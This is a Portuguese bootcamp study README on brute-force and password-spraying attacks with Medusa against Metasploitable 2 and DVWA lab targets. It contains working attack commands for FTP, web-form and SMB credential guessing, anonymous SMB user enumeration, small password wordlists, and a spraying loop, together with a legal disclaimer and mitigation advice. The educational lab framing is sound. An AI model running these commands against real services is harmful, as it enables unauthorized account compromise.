# 🔐 Estudo sobre Ataques de Brute Force com Medusa e Kali Linux

> Documentação de estudo desenvolvida para o desafio de código da **Digital Innovation One (DIO)** — Bootcamp de Cybersecurity. Este repositório reúne minhas **anotações, reflexões e exemplos de código** sobre ataques de força bruta e password spraying contra serviços comuns (FTP, aplicações Web e SMB), utilizando o Kali Linux e a ferramenta Medusa como referência prática.

![status](https://img.shields.io/badge/status-concluído-brightgreen)
![licença](https://img.shields.io/badge/uso-educacional-blue)
![ferramenta](https://img.shields.io/badge/ferramenta-Medusa-red)

---

## ⚠️ Aviso Legal e Ético

Os comandos e exemplos apresentados aqui são **estudos técnicos de referência**, baseados em ferramentas e ambientes propositalmente vulneráveis (**Metasploitable 2** e **DVWA**), criados justamente para fins de treinamento em segurança ofensiva.

- ❌ Nunca execute essas técnicas contra sistemas, redes ou contas que não sejam de sua propriedade ou para os quais você não tenha **autorização explícita e por escrito**.
- ✅ Este material tem fins **estritamente educacionais**, dentro do contexto de formação em Segurança Ofensiva / Pentest.
- 📜 No Brasil, acessar sistema de terceiros sem autorização é crime, previsto na Lei nº 12.737/2012 (Lei Carolina Dieckmann) e no Marco Civil da Internet.

---

## 📑 Sumário

1. [Objetivo do Estudo](#-objetivo-do-estudo)
2. [Fundamentação Teórica](#-fundamentação-teórica)
3. [Exemplos de Wordlists](#-exemplos-de-wordlists)
4. [Exemplo de Código — Brute Force em FTP](#-exemplo-de-código--brute-force-em-ftp)
5. [Exemplo de Código — Brute Force em Formulário Web (DVWA)](#-exemplo-de-código--brute-force-em-formulário-web-dvwa)
6. [Exemplo de Código — Enumeração SMB + Password Spraying](#-exemplo-de-código--enumeração-smb--password-spraying)
7. [Limitações do Medusa](#-limitações-do-medusa)
8. [Recomendações de Mitigação](#-recomendações-de-mitigação)
9. [Reflexões e Principais Aprendizados](#-reflexões-e-principais-aprendizados)
10. [Referências](#-referências)

---

## 🎯 Objetivo do Estudo

- Compreender os diferentes tipos de ataques a credenciais (brute force, dictionary attack, credential stuffing e password spraying) e as diferenças entre eles.
- Entender como o **Kali Linux** e a ferramenta **Medusa** são utilizados em auditoria de segurança, através de exemplos de comandos para três superfícies diferentes: **FTP**, **formulário de login Web (DVWA)** e **SMB**.
- Refletir sobre os riscos observados em cada cenário e propor medidas de mitigação realistas.
- Consolidar, por escrito, o conhecimento adquirido nas aulas do bootcamp.

---

## 📚 Fundamentação Teórica

### O que é um ataque de Brute Force?

É uma técnica de tentativa e erro em que um atacante testa sistematicamente várias combinações de usuário/senha contra um serviço de autenticação, até encontrar uma combinação válida. Pode ser:

| Tipo                    | Descrição                                                                                                                                            |
| ----------------------- | ---------------------------------------------------------------------------------------------------------------------------------------------------- |
| **Brute Force puro**    | Testa todas as combinações possíveis de caracteres (lento, geralmente inviável para senhas longas).                                                  |
| **Dictionary Attack**   | Usa uma lista de senhas prováveis (wordlist) em vez de combinações aleatórias — muito mais eficiente.                                                |
| **Credential Stuffing** | Reutiliza pares usuário:senha vazados em outros serviços, apostando no reuso de senhas pelos usuários.                                               |
| **Password Spraying**   | Inverte a lógica: testa **uma ou poucas senhas comuns** contra **muitos usuários**, evitando bloqueios por tentativas excessivas em uma única conta. |

### Por que o Password Spraying é mais "furtivo"?

Políticas de bloqueio de conta (account lockout) geralmente contam tentativas falhas **por usuário**. Um brute force tradicional (muitas senhas em um usuário) dispara esse bloqueio rapidamente. O password spraying testa poucas senhas (ex.: `Primavera2026`, `Empresa@123`) contra uma lista grande de usuários, ficando abaixo do limiar de bloqueio e sendo mais difícil de detectar.

### Ferramentas do ecossistema (contexto)

Além do Medusa, o curso aborda outras ferramentas de auditoria de credenciais, cada uma com pontos fortes:

- **Hydra** — muito popular, suporta dezenas de protocolos, bom paralelismo.
- **Ncrack** — focado em auditoria de rede em larga escala, sintaxe similar ao Nmap.
- **John the Ripper** — quebra de hashes offline (não testa contra o serviço "ao vivo").
- **WPScan** — especializado em WordPress (enumeração de usuários e brute force de login).
- **Patator** — modular e flexível, escrito em Python.
- **Medusa** — rápido, modular (plugins por serviço), com bom suporte a paralelismo e múltiplos protocolos (FTP, SSH, SMB, HTTP, MySQL, Telnet, entre outros).

### Por que Medusa?

O Medusa é um brute-forcer de login paralelo e modular. Sua arquitetura é baseada em módulos (`.mod`) para cada serviço, o que facilita extensão. Principais parâmetros usados neste projeto:

| Parâmetro | Função                                                         |
| --------- | -------------------------------------------------------------- |
| `-h`      | Host alvo (IP ou hostname)                                     |
| `-H`      | Arquivo com lista de hosts                                     |
| `-u`      | Usuário único                                                  |
| `-U`      | Arquivo com lista de usuários                                  |
| `-p`      | Senha única                                                    |
| `-P`      | Arquivo com lista de senhas                                    |
| `-M`      | Módulo/serviço (ftp, ssh, smbnt, http, web-form, etc.)         |
| `-m`      | Parâmetros extras do módulo (ex.: campos do formulário web)    |
| `-t`      | Número de threads paralelas                                    |
| `-f`      | Para o ataque assim que encontrar a primeira combinação válida |
| `-O`      | Salva resultado em arquivo de log                              |
| `-v`      | Nível de verbosidade                                           |

---

## 📝 Exemplos de Wordlists

Um ponto que me chamou atenção nos estudos: não é preciso usar listas gigantes (tipo `rockyou.txt`) para entender o conceito. Pequenas wordlists "intencionais", simulando senhas fracas comuns em ambientes corporativos mal configurados, já ilustram bem o mecanismo do ataque.

### `wordlists/usuarios.txt`

```
admin
administrator
msfadmin
user
guest
root
test
backup
financeiro
ti
```

### `wordlists/senhas.txt`

```
123456
password
admin
msfadmin
senha123
qwerty
Empresa@123
Primavera2024
trocar123
12345678
```

> 💡 Curiosidade de estudo: a credencial padrão `msfadmin:msfadmin` é a conta de exemplo do próprio Metasploitable 2 — por isso é comumente usada em tutoriais para demonstrar que o ataque "funciona", já que a combinação é conhecida de antemão.

---

## 🧪 Cenário 1 — Brute Force em FTP

O serviço vsftpd 2.3.4 do Metasploitable 2 é um alvo clássico para testes de credenciais.

### Comando utilizado

```bash
medusa -h 192.168.56.20 -U wordlists/usuarios.txt -P wordlists/senhas.txt -M ftp -t 5 -f -O resultados/ftp_resultado.txt
```

**Explicação dos parâmetros:**

- `-M ftp` → módulo específico para o protocolo FTP
- `-t 5` → 5 threads simultâneas (equilíbrio entre velocidade e não sobrecarregar o serviço)
- `-f` → interrompe assim que encontrar a primeira combinação válida
- `-O` → grava o resultado em arquivo de log

### Resultado esperado

```
ACCOUNT FOUND: [ftp] Host: 192.168.56.20 User: msfadmin Password: msfadmin [SUCCESS]
```

### Como seria a validação manual

Uma reflexão importante do estudo: uma ferramenta automatizada pode errar (falso positivo), então o passo seguinte de qualquer auditoria seria sempre confirmar manualmente com o cliente nativo do protocolo:

```bash
ftp 192.168.56.20
Name: msfadmin
Password: msfadmin
```

---

## 🌐 Cenário 2 — Brute Force em Formulário Web (DVWA)

Ataques a formulários web exigem mapear previamente os campos do formulário e a mensagem de erro exibida em caso de falha (para o Medusa saber diferenciar sucesso de fracasso).

### 1. Inspecionar o formulário de login

Via "Inspecionar elemento" do navegador ou `curl`, identifique os nomes dos campos (`username`, `password`, `Login`) e o cookie de sessão (`PHPSESSID`) exigido pelo DVWA.

### 2. Obter um cookie de sessão válido

```bash
curl -c cookies.txt http://192.168.56.20/dvwa/login.php
cat cookies.txt
```

### 3. Comando Medusa com o módulo `web-form`

```bash
medusa -h 192.168.56.20 \
  -u admin \
  -P wordlists/senhas.txt \
  -M web-form \
  -m FORM:"/dvwa/login.php" \
  -m FORM-DATA:"username=^USER^&password=^PASS^&Login=Login" \
  -m DENY-SIGNAL:"Login failed" \
  -T 10
```

**Explicação dos parâmetros do módulo:**

- `FORM` → caminho da página de login
- `FORM-DATA` → corpo da requisição POST, usando os placeholders `^USER^` e `^PASS^`
- `DENY-SIGNAL` → texto que aparece na página **apenas quando o login falha** (usado pelo Medusa para distinguir tentativa malsucedida de bem-sucedida)

### Resultado esperado

```
ACCOUNT FOUND: [web-form] Host: 192.168.56.20 User: admin Password: password [SUCCESS]
```

> ⚠️ Observação de estudo: em muitos casos é necessário manter o cookie de sessão fixo (`-m COOKIE:"PHPSESSID=..."`) para que o DVWA não invalide a sessão a cada tentativa — esse é um detalhe que não aparece à primeira vista e só fica claro quando se estuda o comportamento do módulo `web-form` em profundidade.

---

## 🧷 Cenário 3 — Enumeração SMB + Password Spraying

Este é o cenário em "cadeia": primeiro enumeramos usuários válidos via SMB, depois aplicamos password spraying (poucas senhas contra muitos usuários).

### 1. Enumeração de usuários via `enum4linux` / `rpcclient`

```bash
enum4linux -U 192.168.56.20
```

Ou, manualmente:

```bash
rpcclient -U "" -N 192.168.56.20
rpcclient $> enumdomusers
```

Saída típica (usuários do Metasploitable 2):

```
user:[msfadmin] rid:[0x3e8]
user:[user] rid:[0x3ea]
user:[postgres] rid:[0x3ec]
user:[service] rid:[0x3eb]
```

Salve os usuários encontrados em `wordlists/usuarios_smb.txt`.

### 2. Password spraying com Medusa (módulo `smbnt`)

```bash
medusa -h 192.168.56.20 -U wordlists/usuarios_smb.txt -p "msfadmin" -M smbnt -t 3
```

> Note que aqui usamos `-p` (senha única) em vez de `-P` (lista de senhas) — essa é a essência do password spraying: uma senha comum testada contra **muitos** usuários, em vez de muitas senhas contra um único usuário.

Para testar mais de uma senha comum, mantendo o espaçamento entre tentativas (reduzindo o risco de lockout em um cenário real):

```bash
for senha in "msfadmin" "123456" "Empresa@123"; do
  medusa -h 192.168.56.20 -U wordlists/usuarios_smb.txt -p "$senha" -M smbnt -t 2
  sleep 5
done
```

---

## 🚧 Limitações do Medusa

Um ponto bem destacado na aula extra do curso, e que achei importante registrar como reflexão:

- **Falsos positivos em módulos web**: se o `DENY-SIGNAL` não for exato, o Medusa pode reportar sucesso incorretamente — sempre validar manualmente.
- **Sem suporte nativo a CAPTCHA/2FA**: formulários com proteção adicional exigem outras técnicas ou ferramentas.
- **Sensibilidade a bloqueios de conta**: muitas threads simultâneas podem disparar WAFs, IDS/IPS ou políticas de lockout, interrompendo o teste.
- **Dependência da qualidade da wordlist**: o ataque só é tão bom quanto a lista de usuários/senhas utilizada.
- **Desempenho em alvos com alta latência**: número excessivo de threads (`-t`) pode gerar instabilidade/timeout em vez de ganho real de velocidade.

---

## 🛡️ Recomendações de Mitigação

| Vetor                | Risco identificado                                                               | Mitigação recomendada                                                                                                          |
| -------------------- | -------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------ |
| **FTP**              | Serviço antigo (vsftpd 2.3.4), credenciais fracas/padrão                         | Desativar FTP em favor de SFTP/FTPS; nunca usar credenciais padrão; MFA onde suportado                                         |
| **Login Web (DVWA)** | Sem limite de tentativas, sem CAPTCHA, mensagens de erro genéricas insuficientes | Implementar _rate limiting_, CAPTCHA após N tentativas, bloqueio temporário de IP/conta, autenticação multifator               |
| **SMB**              | Enumeração anônima de usuários (null session), senhas fracas reutilizadas        | Desativar sessões nulas/anônimas, aplicar política de senha forte, segmentar rede, monitorar tentativas de autenticação (SIEM) |
| **Geral**            | Falta de monitoramento e alertas                                                 | Implantar IDS/IPS (ex. Suricata/Snort), logs centralizados, alertas para múltiplas falhas de login em curto intervalo          |
| **Geral**            | Políticas de senha fracas                                                        | Senhas longas (frases-senha), rotação quando necessário, banimento de senhas triviais/vazadas (ex. via Have I Been Pwned API)  |
| **Geral**            | Ausência de MFA                                                                  | Habilitar autenticação multifator em todos os serviços críticos, especialmente administrativos                                 |

---

## 🧠 Reflexões e Principais Aprendizados

- **Brute force vs. password spraying não são a mesma coisa.** Antes do curso, eu via os dois como sinônimos. Entendi que a diferença está na direção da iteração: um fixa o usuário e varia a senha; o outro fixa (ou varia pouco) a senha e varia o usuário — e essa inversão é justamente o que torna o spraying mais difícil de detectar por políticas de lockout tradicionais.
- **Ataques "em cadeia" fazem mais sentido do que ataques isolados.** O cenário de SMB (enumerar usuários primeiro, só depois tentar senhas) me mostrou que um bom teste de intrusão raramente é um único comando — é uma sequência de reconhecimento → coleta de informação → tentativa de acesso.
- **Automação não substitui validação manual.** O próprio Medusa pode gerar falsos positivos, principalmente no módulo `web-form`, quando o `DENY-SIGNAL` não está bem calibrado. Isso me fez entender por que, na prática profissional, todo resultado automatizado precisa ser conferido manualmente antes de virar um "achado" em um relatório de pentest.
- **Serviços legados são o elo mais fraco.** Rever o Metasploitable 2 (FTP anônimo, Samba antigo, ausência de criptografia) deixou claro por que ambientes corporativos com sistemas desatualizados continuam sendo alvo fácil — não é falta de ferramentas de defesa, é falta de atualização e configuração adequada.
- **Mitigações simples têm grande impacto.** _Rate limiting_, MFA e políticas de senha bem definidas não são "sofisticação" — são o básico que, na prática, já elimina a maior parte dos ataques de força bruta simples.
- **Documentar o raciocínio é tão importante quanto executar o ataque.** Escrever este material me forçou a explicar cada parâmetro do Medusa com minhas próprias palavras, o que reforçou muito mais o aprendizado do que apenas copiar comandos de um slide.

---

## 📎 Referências

- [Kali Linux – Site Oficial](https://www.kali.org/)
- [DVWA – Damn Vulnerable Web Application](https://github.com/digininja/DVWA)
- [Medusa – Documentação Oficial](https://github.com/jmk-foofus/medusa)
- [Nmap – Manual Oficial](https://nmap.org/book/man.html)
- [Metasploitable 2 – Rapid7 Docs](https://docs.rapid7.com/metasploit/metasploitable-2/)
- Conteúdo das aulas do Bootcamp de Cybersecurity — Digital Innovation One (DIO)

---

<p align="center">
  Documentação de estudo desenvolvida como parte do desafio de código da <strong>DIO</strong> — Bootcamp de Cybersecurity.<br>
  Conteúdo com fins estritamente educacionais. 🛡️
</p>
